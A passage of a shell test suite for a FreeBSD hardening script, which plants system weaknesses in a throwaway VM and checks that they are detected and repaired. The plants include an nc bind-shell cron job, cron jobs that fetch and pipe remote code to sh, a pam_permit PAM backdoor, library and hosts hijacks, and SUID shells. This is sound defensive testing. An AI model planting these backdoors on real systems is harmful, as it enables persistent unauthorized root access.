#!/bin/sh
# Tests for scripts/ccp-freebsd.sh. Plants problems and changes users, PAM, sshd, pf and rc.conf,
# so run it only as root in a disposable FreeBSD 14 or 15 VM (run.sh in this folder makes one for each group):
#   CCP_TEST_VM=1 sh tests/freebsd/cases.sh [GROUP...]
# The group "packages" needs sudo, doas, nmap and gnuchess (pkg install sudo doas nmap gnuchess),
# the group "apps" needs sudo, bash, vsftpd, apache24 and samba422; "needs", "yesall", "corners" and "walls" need
# sudo, python3, nmap, apache24, nginx, mariadb and postgresql. Start every group in a fresh copy of the machine.
[ "${CCP_TEST_VM:-}" = 1 ] && [ "$(uname -s)" = FreeBSD ] || { echo "Only for a disposable FreeBSD VM (see the top of this file)." >&2; exit 1; }
S=${SCRIPT:-$(cd "$(dirname "$0")/../.." && pwd)/scripts/ccp-freebsd.sh}
OUT=/root/t.out; CONF=/root/t.conf; P=0; F=0
# FreeBSD 15 has no FTP server of its own any more, and its package server has another name
ftpd() { [ -x /usr/libexec/ftpd ]; }
repo() { if pkg -vv | grep -q '^  FreeBSD-ports: {'; then echo FreeBSD-ports; else echo FreeBSD; fi; }
check() { what=$1; shift; if "$@" > /dev/null 2>&1; then P=$((P + 1)); echo "PASS $what"; else F=$((F + 1)); echo "FAIL $what"; fi; }
no() { ! "$@"; }
out() { grep -qE -- "$1" "$OUT"; }
conf() { printf 'AUTHORIZED_ADMINS="alice"\nAUTHORIZED_USERS="bob"\nCRITICAL_SERVICES="%s"\nNEW_PASSWORD="%s"' "$1" "${2:-}" > "$CONF"; }  # no final newline on purpose
audit() { sh "$S" --audit --config "$CONF" --only "$1" > "$OUT" 2>&1; }
# Loads the script and answers every question with yes
# shellcheck disable=SC1090,SC2034
apply() {
  (
    CCP_LIB=1; . "$S"
    ask() {
      EDIT_ERR=0
      # Without the internet these three wait for a very long time
      case $1 in 'Install FreeBSD security'*|'Update all packages'*|'Download the list'*) return 1 ;; esac
      echo "? $1 y"; [ "$MODE" = apply ]
    }
    ask_lists() { :; }
    main --apply --config "$CONF" --only "$1"
  ) > "$OUT" 2>&1
}
undo() { sh "$S" --undo "$(ls /root/ccp-freebsd/backups | tail -n 1)" > /root/undo.out 2>&1; sleep 1; }
snap() { { find -x /etc /home /usr/local/etc /boot/loader.conf -exec stat -f '%Mp%Lp %u:%g %N' {} +; find -x /etc /home /usr/local/etc -type f ! -name '*.db' -exec md5 -r {} +; } | sort; }

setup() {
  pw usershow alice > /dev/null 2>&1 || { pw useradd alice -m -s /bin/sh -G wheel; echo 'Good!Pass2026x' | pw usermod alice -h 0; }
  pw usershow bob > /dev/null 2>&1 || { pw useradd bob -m -s /bin/sh; echo 'Good!Pass2026y' | pw usermod bob -h 0; }
}

users() {
  conf ssh 'TestStrong!2026#9'
  pw useradd mallory -m -s /bin/sh; pw useradd ghost -u 70000 -m -s /bin/sh; pw useradd evil0 -o -u 0 -g 0 -d /root -s /bin/sh
  pw useradd nopw -m -s /bin/sh -w none; pw useradd twin -o -u "$(id -u alice)" -s /bin/sh
  pw useradd svc -u 555 -s /bin/sh; pw usermod games -s /bin/sh; pw groupmod operator -m bob; pw usermod bob -g wheel; echo x | pw usermod toor -h 0
  su alice -c 'sleep 200' > /dev/null 2>&1 & sleep 1
  audit users
  for t in 'UID 0.*evil0' 'user: mallory' 'user: ghost' 'nopw can log in WITHOUT' 'toor .*has a password' 'same UID.*alice twin' 'games .UID 7. has a login shell' 'neither FreeBSD nor a package.*svc' 'bob is in the group operator' 'bob has wheel as PRIMARY'; do check "audit reports: $t" out "$t"; done
  apply users
  for u in mallory ghost evil0 nopw twin; do check "$u is deleted" no pw usershow "$u"; done
  check "home of mallory is kept" test -d /home/mallory
  check "root and toor still exist" pw usershow toor
  check "toor has no password" grep -q '^toor:\*:' /etc/master.passwd
  check "alice's processes survive the deletion of twin" pgrep -u alice sleep
  check "a system account has no shell" grep -q '^games:.*/usr/sbin/nologin$' /etc/passwd; check "an unknown system account is deleted" no pw usershow svc
  check "bob has no wheel or operator rights" no sh -c 'id -Gn bob | tr " " "\n" | grep -qE "^(wheel|operator)$"'
  check "alice is still in wheel" sh -c 'id -Gn alice | tr " " "\n" | grep -qx wheel'
  check "new password is set" sh -c 'grep "^bob:" /etc/master.passwd | grep -qF ":\$6\$"'
  check "nothing reported FIXED by mistake" no out 'NOT \(fully\)'
}

auth() {
  conf ssh; echo 'Root!Pass2026x' | pw usermod root -h 0; cp /etc/pam.d/su /root/su.pam; echo 'auth sufficient pam_permit.so' > /etc/pam.d/su.new; cat /etc/pam.d/su >> /etc/pam.d/su.new; cat /etc/pam.d/su.new > /etc/pam.d/su; rm /etc/pam.d/su.new
  check "(plant) bob becomes root without a password" sh -c 'su bob -c "su root -c id" < /dev/null | grep -q uid=0'
  audit auth; check "audit reports the PAM backdoor" out 'CRITICAL.*pam.d/su'
  check "stock PAM files give no alarm" test "$(grep -c 'PAM' "$OUT")" -le 2
  apply auth
  check "PAM backdoor is closed" no sh -c 'su bob -c "su root -c id" < /dev/null | grep -q uid=0'
  check "login.conf: umask 027" sh -c 'su -l alice -c umask | grep -q 27'
  check "login.conf: passwords expire" grep -q 'passwordtime=90d' /etc/login.conf
  check "login.conf is still valid" cap_mkdb -f /root/lc.tmp /etc/login.conf
  check "weak password is refused" no sh -c 'printf "short1\nshort1\n" | su bob -c "passwd -l" '
  check "passwords of alice and bob expire" sh -c 'awk -F: "(\$1 == \"alice\" || \$1 == \"bob\") && \$6 > 0" /etc/master.passwd | wc -l | grep -q 2'
  check "nothing went wrong" no out 'NOT \(fully\)|not valid'
  audit auth; check "second audit is clean" no out '^\[(CRITICAL|HIGH)'
}

permissions() {
  conf ssh; chmod 644 /etc/master.passwd; chmod 666 /etc/rc.conf; chmod 755 /home/alice
  mkdir -p /usr/local/bin; cp /bin/sh /usr/local/bin/sysupd; chmod 4755 /usr/local/bin/sysupd; cp /bin/sh /tmp/.x; chmod 4755 /tmp/.x; mkdir -p /opt/ww; chmod 777 /opt/ww; touch /home/bob/f; chmod 666 /home/bob/f
  snap > /root/a
  apply permissions
  check "master.passwd is 600" test "$(stat -f %Lp /etc/master.passwd)" = 600
  check "rc.conf is not writable by others" test "$(stat -f %Lp /etc/rc.conf)" = 644
  for f in /usr/local/bin/sysupd /tmp/.x; do check "no SUID on $f" no test -u "$f"; done
  check "stock SUID programs are not touched" test -u /usr/bin/su
  check "stock SUID programs are not reported" test "$(grep -c 'SUID/SGID program that is not' "$OUT")" = 2
  check "world-writable directory is fixed" test "$(stat -f %Lp /opt/ww)" = 775
  undo; snap > /root/b; check "--undo brings back every mode and owner" cmp /root/a /root/b; diff /root/a /root/b | head -5
  check "--undo brings back modes outside /etc" test "$(stat -f %Lp /opt/ww)" = 777
  rm -rf /usr/local/bin/sysupd /tmp/.x /opt/ww /home/bob/f; chmod 600 /etc/master.passwd; chmod 644 /etc/rc.conf
}

firewall() {
  conf ssh; apply firewall
  check "pf is on" sh -c 'pfctl -s info | grep -q "Status: Enabled"'
  check "pf starts at boot" test "$(sysrc -n pf_enable)" = YES
  check "pf blocks by default" sh -c 'pfctl -s rules | grep -qE "^block drop in log all"'
  check "SSH stays open" sh -c 'pfctl -s rules | grep -qE "port = (22|ssh)"'
  check "outgoing traffic works" sh -c 'nc -z -w 5 10.0.2.3 53 || nc -zu -w 5 10.0.2.3 53'
  audit firewall; check "second audit accepts it" no out '^\[HIGH'
  undo; check "--undo turns pf off" sh -c 'pfctl -s info | grep -q "Status: Disabled"'
  check "--undo removes pf.conf" no test -s /etc/pf.conf
}

ssh() {
  conf ssh; cp /etc/ssh/sshd_config /root/sshd.keep
  printf 'PermitEmptyPasswords yes\nX11Forwarding yes\nMatch User bob\n  X11Forwarding yes\n  PermitRootLogin yes\n' >> /etc/ssh/sshd_config
  sed -i '' 's/^PermitRootLogin.*/PermitRootLogin yes/' /etc/ssh/sshd_config
  audit ssh
  for t in 'root log in' 'PermitEmptyPasswords' 'Match block'; do check "audit reports: $t" out "HIGH.*$t"; done
  sed -i '' 's/PermitRootLogin yes$/PermitRootLogin prohibit-password/' /etc/ssh/sshd_config
  apply ssh
  check "sshd refuses root" sh -c 'sshd -T | grep -qx "permitrootlogin no"'
  check "sshd refuses empty passwords" sh -c 'sshd -T | grep -qx "permitemptypasswords no"'
  check "configuration is valid" sshd -t
  check "Match block is untouched" sh -c 'sed -n "/^Match/,\$p" /etc/ssh/sshd_config | grep -q "X11Forwarding yes"'
  cat /root/sshd.keep > /etc/ssh/sshd_config; service sshd reload > /dev/null
}

services() {
  conf ssh; echo 'ftp stream tcp nowait root /usr/libexec/ftpd ftpd -l' >> /etc/inetd.conf
  sysrc inetd_enable=YES rpcbind_enable=YES > /dev/null; service inetd start > /dev/null; service rpcbind start > /dev/null; sleep 1
  audit services; for t in 'inetd is on' 'rpcbind is on' 'inetd.conf starts'; do check "audit reports: $t" out "$t"; done
  apply services
  for s in inetd rpcbind; do check "$s is stopped" no service $s onestatus; check "$s does not start at boot" test "$(sysrc -n ${s}_enable)" = NO; done
  check "inetd.conf is empty" no grep -qE '^[^#]' /etc/inetd.conf
  check "sshd is still running" service sshd status
  check "syslogd is closed to the network and running" sh -c 'service syslogd status && ! sockstat -46l | grep -q :514'
}

kernel() {
  conf ssh; echo 'net.inet.ip.redirect=1' >> /etc/sysctl.conf; apply kernel
  check "users cannot see each other's processes" test "$(su alice -c 'ps ax -o user=' | sort -u | grep -c root)" = 0
  check "sysctl.conf is changed, not doubled" test "$(grep -c '^net.inet.ip.redirect=' /etc/sysctl.conf)" = 1
  check "no setting failed" out 'FIXED.*Kernel settings are active'
  audit kernel; check "second audit is clean" out 'already hardened'
}

backdoors() {
  conf ssh
  echo '* * * * * root nc -l 4444 -e /bin/sh' >> /etc/crontab; echo '* * * * * /usr/bin/fetch -qo - http://1.2.3.4/x | sh' > /var/cron/tabs/bob; chmod 600 /var/cron/tabs/bob
  printf '5 3 * * * /usr/bin/true\n' > /var/cron/tabs/root; echo 'nc -l 5555 &' > /etc/rc.local; echo 'nc -l 6666 &' >> /home/bob/.profile
  mkdir -p /usr/local/etc/rc.d; printf '#!/bin/sh\npython3 -c "import pty"\n' > /usr/local/etc/rc.d/updater; echo '# x' >> /etc/rc.d/ntpd
  echo 'libcrypt.so.5 /tmp/evil.so' >> /etc/libmap.conf; echo '6.6.6.6 www.google.com' >> /etc/hosts; echo '6.6.6.7 bank.example.com' >> /etc/hosts
  mkdir -p /usr/local/bin; cp /bin/ls /usr/local/bin/ls; echo 'x=$(id)' >> /etc/rc.conf
  nc -l 7777 > /dev/null 2>&1 & sleep 1
  audit backdoors
  for t in '/etc/crontab' 'cron/tabs/bob' '/etc/rc.local' 'bob/.profile' 'rc.d/updater' '/etc/rc.d/ntpd' 'libmap.conf' '/etc/hosts' 'imitates the system program .ls' 'rc.conf runs commands' 'listens on .*7777'; do check "audit reports: $t" out "^\[(CRITICAL|HIGH)\].*$t"; done
  sed -i '' '/^x=/d' /etc/rc.conf
  apply backdoors
  for f in /etc/crontab /var/cron/tabs/bob /etc/rc.local /home/bob/.profile; do check "$f has no active nc or download" no grep -qE '^[^#]*(nc -l|fetch )' "$f"; done
  check "root's own cron job is kept" grep -q '^5 3 .*true' /var/cron/tabs/root
  check "libmap.conf is clean" no grep -q '^libcrypt' /etc/libmap.conf
  check "both hosts lines are disabled" test "$(grep -c '^# DISABLED-BY-CCP: 6\.6\.6' /etc/hosts)" = 2
  check "localhost still works" grep -qE '^127\.0\.0\.1[[:space:]]+localhost' /etc/hosts
  check "fake ls is gone" no test -e /usr/local/bin/ls
  check "listener is killed" no pgrep -f 'nc -l 7777'
  undo; check "--undo restores crontab" grep -q '^\* .*nc -l 4444' /etc/crontab
}

files() {
  conf ssh; echo keep > /home/bob/song.mp3; echo x > '/home/bob/my holiday.avi'; echo pw > /home/bob/passwords.txt
  mkdir -p "/home/bob/a
/usr/local/keep" /usr/local/keep; echo keep > /usr/local/keep/x.mp3; echo x > "/home/bob/a
/usr/local/keep/x.mp3"
  apply files
  check "media is deleted" no test -e /home/bob/song.mp3
  check "a space in the name is no problem" no test -e '/home/bob/my holiday.avi'
  check "a line break in a name does not delete another file" test -e /usr/local/keep/x.mp3
  check "...and is reported" out 'line break or tab'
  check "password file is reported, not deleted" test -e /home/bob/passwords.txt
  undo; check "--undo brings the media back" grep -q keep /home/bob/song.mp3
}

packages() {
  echo 'Root!Pass2026x' | pw usermod root -h 0
  command -v visudo > /dev/null && command -v doas > /dev/null || { echo "SKIP packages (sudo and doas are not installed)"; return; }
  conf ssh; D=/usr/local/etc/sudoers.d; mkdir -p $D /opt/x
  echo "#$(id -u bob) ALL=(ALL) NOPASSWD: ALL" > $D/a; echo 'bob ALL=(ALL) NOPASSWD: /usr/bin/id, NOPASSWD: /usr/bin/true' > $D/b
  echo 'alice ALL=(ALL) NOPASSWD: ALL' > $D/c; echo 'bob ALL=(ALL) NOPASSWD: ALL' > /opt/x/inc; chmod 440 $D/* /opt/x/inc; echo '@include /opt/x/inc' >> /usr/local/etc/sudoers
  printf 'permit nopass :wheel\npermit nopass keepenv bob as root\n' > /usr/local/etc/doas.conf
  check "(plant) bob is root through sudo and doas" sh -c 'su bob -c "sudo -n id -u" | grep -qx 0 && su bob -c "doas -n id -u" | grep -qx 0'
  apply sudo
  check "bob has no sudo rights" sh -c 'sudo -l -U bob | grep -q "not allowed"'
  check "alice keeps sudo, with a password" sh -c 'sudo -l -U alice | grep -q "(ALL) ALL" && ! sudo -l -U alice | grep -q NOPASSWD'
  check "doas asks for a password" no su bob -c 'doas -n id -u'
  check "bob in doas.conf is reported" out "doas.conf gives rights to 'bob'"
  check "sudoers is valid" visudo -c
  pkg info -e nmap || { echo "SKIP nmap (not installed)"; return; }
  audit software; for n in nmap gnuchess; do check "audit reports $n" out "HIGH.*$n"; done
  check "sudo is not called prohibited" no out 'prohibited.*: sudo'
  apply software; for n in nmap gnuchess; do check "$n is removed" no pkg info -e $n; done
  check "sudo is still installed" pkg info -e sudo
}

safety() {
  conf ssh; before=$(snap | md5); audit "$(sh "$S" --list | tr '\n' ',')"; after=$(snap | md5)
  check "audit of all sections changes nothing" test "$before" = "$after"
  check "last config line without a newline is read" out 'Critical services: +ssh'
  for o in --undo --config --only; do sh "$S" $o > /dev/null 2>&1; check "$o without a value stops" test $? = 1; done
  sh "$S" --undo ../../etc > /dev/null 2>&1; check "--undo refuses a path" test $? = 1
  # Two runs in the same second: the first one keeps its list, or nothing could be undone
  # shellcheck disable=SC1090,SC2034
  ( CCP_LIB=1; . "$S"; mkdir -p "$BK"; echo keep > "$MANIFEST"; echo "$BK" > /root/first; ask_lists() { :; }; main --audit --config "$CONF" --only kernel ) > "$OUT" 2>&1
  first=$(cat /root/first); check "a second run in the same second gets its own name" out "findings-${first##*/}-2[.]txt"; check "...the first one can still be undone" grep -qx keep "$first/manifest"; rm -rf "$first"
  # shellcheck disable=SC1090,SC2034
  ( CCP_LIB=1; . "$S"; MODE=apply; REPORT=/root/t.rep; RUN_ID=x; MANIFEST=/root/t.man; : > $MANIFEST; BK=/dev/null/no; TMP=/tmp; set_kv /etc/login.access ZZ = 1 ) > "$OUT" 2>&1
  check "no backup, no edit" no grep -q ZZ /etc/login.access
  check "...and the run stops" out 'Could not back up'
}

review() {
  # The findings of an independent review: each of these went wrong in the first version
  conf ssh; echo 'Root!Pass2026x' | pw usermod root -h 0
  stock=/var/db/etcupdate/current/etc
  sed -i '' 's/^auth.*pam_unix.*/auth required pam_permit.so/' /etc/pam.d/system
  check "(plant) su works without a password" sh -c 'su alice -c "su root -c id" < /dev/null | grep -q uid=0'
  printf 'default:\\\n\t:priority=0:maxproc=100:umask=022:\\\n\t:passwd_format=md5:\nother:\\\n\t:umask=002:\n' > /etc/login.conf; cap_mkdb /etc/login.conf
  apply auth
  check "a replaced PAM line: su asks for a password again" no sh -c 'su alice -c "su root -c id" < /dev/null | grep -q uid=0'
  check "...and the login check is there" grep -qE '^auth.*required.*pam_unix' /etc/pam.d/system
  check "other settings on a login.conf line are kept" grep -q 'maxproc=100' /etc/login.conf
  check "other login classes are left alone" grep -q 'umask=002' /etc/login.conf
  check "login.conf has the new values" sh -c 'su -l bob -c umask | grep -q 27'
  cat $stock/login.conf > /etc/login.conf; cap_mkdb /etc/login.conf

  pw usermod root -h -; pw usermod alice -w none 2> /dev/null || sed -i '' 's/^alice:[^:]*:/alice::/' /etc/master.passwd && pwd_mkdb -p /etc/master.passwd
  cat $stock/pam.d/system > /etc/pam.d/system
  sh "$S" --apply --yes --config "$CONF" --only auth < /dev/null > "$OUT" 2>&1
  check "--yes keeps nullok while an admin has no password" grep -qE '^auth.*nullok' /etc/pam.d/system
  check "...and says why" out 'Not changed: these accounts could not log in.*alice'
  echo 'Good!Pass2026x' | pw usermod alice -h 0; echo 'Root!Pass2026x' | pw usermod root -h 0

  echo '* * * * * /usr/bin/fetch -qo - http://6.6.6.6/x | sh' > /root/ct; pw useradd mallory -m; crontab -u mallory /root/ct; echo mail > /var/mail/mallory
  apply users
  check "crontab of a deleted user is shown" out '6\.6\.6\.6'
  undo; check "--undo brings back crontab, mailbox and account" sh -c 'test -s /var/cron/tabs/mallory && test -s /var/mail/mallory && pw usershow mallory'
  pw userdel mallory

  pw usermod bob -d /; pw useradd carol -d /tmp -s /bin/sh
  sh "$S" --apply --yes --config "$CONF" --only permissions < /dev/null > "$OUT" 2>&1
  check "a home of / or /tmp does not close the system" test "$(stat -f %Lp /)$(stat -f %Mp%Lp /tmp)" = 7551777
  check "...but is reported" out 'system directory / as home'
  pw usermod bob -d /home/bob; pw userdel carol

  dd if=/dev/zero of=/root/md.img bs=1m count=20 2> /dev/null; md=$(mdconfig -f /root/md.img); newfs "/dev/$md" > /dev/null; mkdir -p /srv; mount "/dev/$md" /srv; cp /bin/sh /srv/.x; chmod 4755 /srv/.x
  audit permissions; check "a SUID shell on another disk is found" out 'CRITICAL.*/srv/.x'
  umount /srv; mdconfig -d -u "$md"

  check "SSH is noticed without SSH_CONNECTION (sudo, su)" env -u SSH_CONNECTION sh -c "CCP_LIB=1 . $S; in_ssh"
  mkdir -p /etc/ssh/sshd_config.d; echo 'PermitEmptyPasswords yes' > /etc/ssh/sshd_config.d/00.conf; cp /etc/ssh/sshd_config /root/sshd.keep
  { echo 'Include /etc/ssh/sshd_config.d/*.conf'; cat /root/sshd.keep; } > /etc/ssh/sshd_config
  apply ssh; check "a setting from an included file is not called FIXED" out 'HIGH.*permitemptypasswords=yes|HIGH.*PermitEmptyPasswords=yes'
  check "...no FIXED" no out '^\[FIXED\].*Hardened'
  cat /root/sshd.keep > /etc/ssh/sshd_config; rm /etc/ssh/sshd_config.d/00.conf; service sshd reload > /dev/null

  # "flags any": otherwise this rule would block the SSH connection that runs the tests
  printf 'block all\npass quick all flags any\n' > /etc/pf.conf; kldload pf 2> /dev/null; sysrc pf_enable=YES > /dev/null; pfctl -ef /etc/pf.conf 2> /dev/null
  audit firewall; check "pf that lets everything in is reported" out 'HIGH.*lets everything in'
  pfctl -d 2> /dev/null; sysrc pf_enable=NO > /dev/null; apply firewall
  check "pf is on" sh -c 'pfctl -s info | grep -q "Status: Enabled"'
  undo; check "--undo turns pf off although pf.conf existed" sh -c 'pfctl -s info | grep -q "Status: Disabled"'
  check "--undo brings the old pf.conf back" grep -q 'pass quick all' /etc/pf.conf; rm /etc/pf.conf

  conf 'ssh ftp'; echo 'ftp stream tcp nowait root /usr/libexec/ftpd ftpd -l' >> /etc/inetd.conf; echo 'daytime stream tcp nowait root internal' >> /etc/inetd.conf
  sysrc inetd_enable=YES > /dev/null; service inetd start > /dev/null; echo 'rpcbind_enable="YES"' > /etc/rc.conf.local
  apply services
  check "inetd stays on for a critical ftp" service inetd onestatus
  check "...with only that line" test "$(grep -vcE '^(#|$)' /etc/inetd.conf)" = 1
  check "no false alarm about jails" no out 'jail is on'
  undo; check "--undo covers rc.conf.local" grep -q 'YES' /etc/rc.conf.local; rm /etc/rc.conf.local
  service inetd stop > /dev/null; sysrc inetd_enable=NO > /dev/null; conf ssh

  chmod 666 /etc/rc.conf; printf '%s' "$(cat /etc/crontab; echo '1 1 * * * root /usr/bin/updatectl -q')" > /etc/crontab; chmod 666 /etc/crontab
  audit backdoors; check "added jobs in /etc/crontab are shown" out 'updatectl'
  apply permissions,services,logging
  undo; check "--undo keeps modes when a file was also edited" test "$(stat -f %Lp /etc/rc.conf /etc/crontab | tr '\n' ' ')" = '666 666 '
  chmod 644 /etc/rc.conf /etc/crontab
  # shellcheck disable=SC1090,SC2034
  ( CCP_LIB=1; . "$S"; BK=/root/bk; MANIFEST=/root/man; REPORT=/root/rep; TMP=/root; mkdir -p $BK; : > $MANIFEST; add_line /etc/crontab '# new' )
  check "a line is added after a file without a final newline" sh -c 'tail -n 2 /etc/crontab | head -n 1 | grep -q "updatectl -q$"'
  cat $stock/crontab > /etc/crontab

  echo '+ +' > /etc/hosts.equiv; echo 'evil: "|/bin/sh"' >> /etc/mail/aliases
  audit backdoors; check "hosts.equiv is reported" out 'CRITICAL.*hosts.equiv'; check "a program in the mail aliases is reported" out 'aliases that start'
  rm /etc/hosts.equiv; sed -i '' '/^evil/d' /etc/mail/aliases

  printf 'AUTHORIZED_ADMINS="alice"   # the captain\nAUTHORIZED_USERS=bob # member\nCRITICAL_SERVICES="ssh"\n' > "$CONF"
  audit users; check "comments after the lists are ignored" no out 'Unauthorized user: (alice|bob)|captain|member'
  printf 'AUTHORIZED_ADMINS="ali;ce"\n' > "$CONF"; sh "$S" --audit --config "$CONF" --only users > "$OUT" 2>&1; check "a name that cannot be right stops the run" test $? = 1
  if command -v visudo > /dev/null; then
    conf ssh; pw groupadd sudo -M bob; printf ' bob ALL=(ALL) ALL\n%%sudo ALL=(ALL) ALL\n' > /usr/local/etc/sudoers.d/x; chmod 440 /usr/local/etc/sudoers.d/x
    apply sudo; check "indented sudo rules and %sudo are disabled" sh -c 'sudo -l -U bob | grep -q "not allowed"'
    echo 'alice ALL=(ALL) NOPASSWD: ALL' > /usr/local/etc/sudoers.d/x; pw usermod alice -h -
    sh "$S" --apply --yes --config "$CONF" --only sudo < /dev/null > "$OUT" 2>&1; check "--yes: an admin without a password keeps sudo" sh -c 'su -m alice -c "sudo -n id -u" | grep -qx 0'
  fi
}

# Runs a function of the script: lib 'CODE' (after setting the usual variables)
# shellcheck disable=SC1090,SC2034
lib() { ( CCP_LIB=1; . "$S"; TMP=$(mktemp -d); BK=$TMP/bk; MANIFEST=$TMP/man; REPORT=$TMP/rep; ME=root; MODE=audit; : > "$MANIFEST"; eval "$1"; rm -rf "$TMP" ); }

review2() {
  # The findings of the second look by the same reviewer
  conf ssh; echo 'Root!Pass2026x' | pw usermod root -h 0
  printf 'auth sufficient pam_unix.so no_warn try_first_pass\n' > /root/s; grep -v '^auth' /etc/pam.d/system >> /root/s; cat /root/s > /etc/pam.d/system
  audit auth; check "'sufficient' as the only password check is reported" out 'CRITICAL.*pam.d/system'
  apply auth; check "...and repaired" grep -qE '^auth.*required.*pam_unix' /etc/pam.d/system
  audit auth; check "the script's own PAM changes are not reported" no out 'differs|backdoor'
  echo 'session optional pam_exec2.so' >> /etc/pam.d/system; audit auth; check "other changes to a PAM file are shown" out "HIGH.*pam.d/system differs"
  sed -i '' '/pam_exec2/d' /etc/pam.d/system

  echo 'Port 2022' >> /etc/ssh/sshd_config
  check "the port where sshd really listens stays open" sh -c "echo '$(lib ssh_ports | tr '\n' ' ')' | grep -q 22/tcp"
  check "...also without SSH_CONNECTION" sh -c "echo '$(unset SSH_CONNECTION; lib ssh_ports | tr '\n' ' ')' | grep -q ' *22/tcp'"
  sed -i '' '/^Port 2022/d' /etc/ssh/sshd_config
  echo 'telnet stream tcp nowait root /usr/local/libexec/telnetd telnetd' >> /etc/inetd.conf
  check "the port of a critical service in inetd is opened" sh -c "echo '$(lib 'CRITICAL_SERVICES="ssh telnet"; wanted_ports' | tr '\n' ' ')' | grep -q 23/tcp"
  sed -i '' '/^telnet/d' /etc/inetd.conf

  kldload pf 2> /dev/null      # rules are only loaded, pf itself stays off
  pfr() { printf "$1" | pfctl -f - 2> /dev/null; audit firewall; }
  pfr 'block in all\npass in quick on lo0 all\npass out all\n'; check "pf: rules for lo0 give no alarm" no out 'lets everything in'
  pfr 'pass all\nblock in all\npass in proto tcp to port 22\n'; check "pf: an early 'pass all' that is blocked later gives no alarm" no out 'lets everything in'
  pfr 'block in all\npass in proto tcp all\npass in proto udp all\n'; check "pf: everything open by protocol is reported" out 'lets everything in'
  pfr 'block in all\npass in all\n'; check "pf: a late 'pass in all' is reported" out 'lets everything in'

  pw useradd me0 -o -u 0 -g 0 -d /root -s /bin/sh
  SUDO_USER=me0 sh "$S" --audit --config "$CONF" --only users > "$OUT" 2>&1; check "UID 0 is reported even if it is you" out 'CRITICAL.*me0'; pw userdel me0
  printf 'NEW_PASSWORD="Str0ng!Pa"ss#9x"\nAUTHORIZED_USERS="4dmin"\n' > /root/q.conf
  check "a password with a quote and # is read whole" test "$(lib 'load_config /root/q.conf; echo "$NEW_PASSWORD"')" = 'Str0ng!Pa"ss#9x'
  check "a name can start with a digit" test "$(lib 'load_config /root/q.conf; check_names; echo ok')" = ok
  printf '* * * * *\troot\t/usr/bin/updatectl; : freebsd-update cron\n' >> /etc/crontab
  audit backdoors,updates; check "a job cannot hide behind the update command" out 'updatectl'; pkg info -e FreeBSD-runtime || check "...nor count as automatic updates" out 'not downloaded automatically'

  command -v visudo > /dev/null || { echo "SKIP sudo (not installed)"; return; }
  echo 'Good!Pass2026x' | pw usermod alice -h 0; X=/usr/local/etc/sudoers.d/x
  echo 'bob ALL=(ALL) NOPASSWD: ALL' > $X; chmod 644 $X; check "(plant) sudo obeys a file with mode 644" sh -c 'su bob -c "sudo -n id -u" | grep -qx 0'
  apply sudo; check "a sudoers file with the wrong mode is checked" sh -c 'sudo -l -U bob | grep -q "not allowed"'
  printf 'User_Alias ADMINS = root, alice\nUser_Alias MIX = alice, bob\nADMINS ALL=(ALL) ALL\nMIX ALL=(ALL) ALL\n' > $X; chmod 440 $X
  apply sudo; check "an alias with authorized admins keeps working" sh -c 'sudo -l -U alice | grep -q "(ALL) ALL"'
  check "...and an unauthorized member is reported" out "HIGH.*'MIX'.*bob"; check "...but not the clean alias" no out "'ADMINS'"
}

jailclient() {
  # A jail with its own network as another computer (10.9.9.2); this machine is 10.9.9.1 for it
  kldload if_epair 2> /dev/null; E=$(ifconfig epair create); X=${E%a}b
  jail -c name=cl path=/ vnet "vnet.interface=$X" persist
  ifconfig "$E" inet 10.9.9.1/24 up; jexec cl ifconfig "$X" inet 10.9.9.2/24 up; jexec cl ifconfig lo0 up; sleep 3
}
nojail() { jail -r cl; ifconfig "$E" destroy; }
pfoff() { pfctl -d 2> /dev/null; sysrc pf_enable=NO > /dev/null; rm -f /etc/pf.conf; }
getftp() { rm -f /tmp/got; jexec cl timeout 25 fetch -T 8 -o /tmp/got ftp://10.9.9.1/x.txt > /dev/null 2>&1; grep -q hello /tmp/got; }

review3() {
  # The findings of the second swarm that need no packages. SSH_CONNECTION stays, so the tests keep their connection.
  conf ssh; echo 'Root!Pass2026x' | pw usermod root -h 0; stock=/var/db/etcupdate/current/etc

  echo 'staff2:*:0:bob' >> /etc/group; echo 'grpa:*:7001:' >> /etc/group; echo 'grpb:*:7001:bob' >> /etc/group
  check "(plant) bob has GID 0" sh -c 'id -G bob | tr " " "\n" | grep -qx 0'
  pw useradd sysx -u 556 -d /nonexistent -s /nonexistent; echo '+:::::::::' >> /etc/master.passwd; pw lock bob 2> /dev/null
  audit users,auth
  check "a second group with GID 0 is reported" out 'CRITICAL.*staff2.*bob'
  check "other groups with the same GID are reported" out 'HIGH.*GID 7001: grpa grpb'
  check "a shell that does not exist gives no alarm" no out 'sysx'
  check "a NIS line is named as such" out 'HIGH.*NIS lines'; check "...and not taken for an account" no out '\+ can log in|bad number'
  check "a locked authorized user is reported" out 'bob is locked'
  sed -i '' '/^+/d' /etc/master.passwd; apply users
  check "bob no longer has GID 0" no sh -c 'id -G bob | tr " " "\n" | grep -qx 0'
  check "wheel is still there" sh -c 'pw groupshow wheel | grep -q alice'
  check "bob is unlocked" no grep -q '^bob:\*LOCKED' /etc/master.passwd
  sed -i '' -e '/^grp[ab]:/d' -e '/^staff2:/d' /etc/group; pw userdel sysx

  SUDO_USER=bob sh "$S" --apply --yes --config "$CONF" --only users < /dev/null > "$OUT" 2>&1
  check "running the script does not make you an admin" no sh -c 'pw groupshow wheel | grep -q bob'
  pw groupmod wheel -m bob; SUDO_USER=bob; export SUDO_USER; apply users; unset SUDO_USER
  check "you in wheel, but a normal user in the lists: reported" out 'HIGH.*bob is in the group wheel'
  check "...and never removed" sh -c 'pw groupshow wheel | grep -q bob'; pw groupmod wheel -d bob

  sed -i '' -e 's/:umask=022:/:umask=077:/' -e 's/:passwordtime=[^:]*:/:/' /etc/login.conf; cap_mkdb /etc/login.conf; apply auth
  check "a stricter umask is kept" sh -c 'su -l alice -c umask | grep -q 77'; check "...and the rest is set" grep -q 'passwordtime=90d' /etc/login.conf
  cat $stock/login.conf > /etc/login.conf; cap_mkdb /etc/login.conf

  chown bob /usr/sbin/cron; pw groupadd grpc; chgrp grpc /etc/devd.conf; chmod 664 /etc/devd.conf
  mkdir -p /mnt/t; mount -t tmpfs tmpfs /mnt/t; cp /bin/sh /mnt/t/.x; chmod 4755 /mnt/t/.x
  audit permissions
  check "a system program that belongs to a user is reported" out 'CRITICAL.*/usr/sbin/cron'; check "a settings file that a group can change is reported" out 'HIGH.*/etc/devd.conf'
  check "a SUID shell on a tmpfs is found" out 'CRITICAL.*/mnt/t/.x'
  apply permissions
